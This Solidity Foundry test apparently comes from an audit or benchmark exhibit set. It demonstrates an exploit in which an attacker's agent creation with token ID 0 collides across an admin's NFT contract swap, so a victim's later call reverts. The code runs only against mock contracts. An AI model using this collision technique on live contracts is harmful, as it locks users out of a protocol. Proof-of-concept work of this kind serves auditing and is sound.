// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address alice = address(0xA11CE);
        address bob = address(0xB0B);

        MockERC721 oldNft = new MockERC721();
        MockERC721 newNft = new MockERC721();

        oldNft.mint(alice, 0);
        oldNft.mint(bob, 1);
        newNft.mint(bob, 0);

        blueprint.setNFTContractAddress(address(oldNft));

        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));

        bytes memory beforeData = _agentCalldata(
            keccak256("bob-before-project"), "proposal-before", "https://example.com", 1
        );

        vm.prank(bob);
        bool okBefore = _probe("bob_create_agent_token0", address(blueprint), beforeData);
        assertTrue(okBefore, "before probe should succeed");

        bytes memory attackData = _agentCalldata(
            keccak256("alice-attack-project"), "proposal-attack", "https://example.com", 0
        );
        vm.prank(alice);
        blueprint.createAgentWithNFT(
            keccak256("alice-attack-project"), "proposal-attack", address(0), "https://example.com", 0
        );

        blueprint.setNFTContractAddress(address(newNft));

        bytes memory afterData = _agentCalldata(
            keccak256("bob-after-project"), "proposal-after", "https://example.com", 0
        );

        vm.prank(bob);
        bool okAfter = _probe("bob_create_agent_token0", address(blueprint), afterData);
        assertFalse(okAfter, "after probe should revert due to tokenId collision");
    }

    function _agentCalldata(bytes32 projectId, string memory proposal, string memory url, uint256 tokenId)
        private
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            proposal,
            address(0),
            url,
            tokenId
        );
    }
}
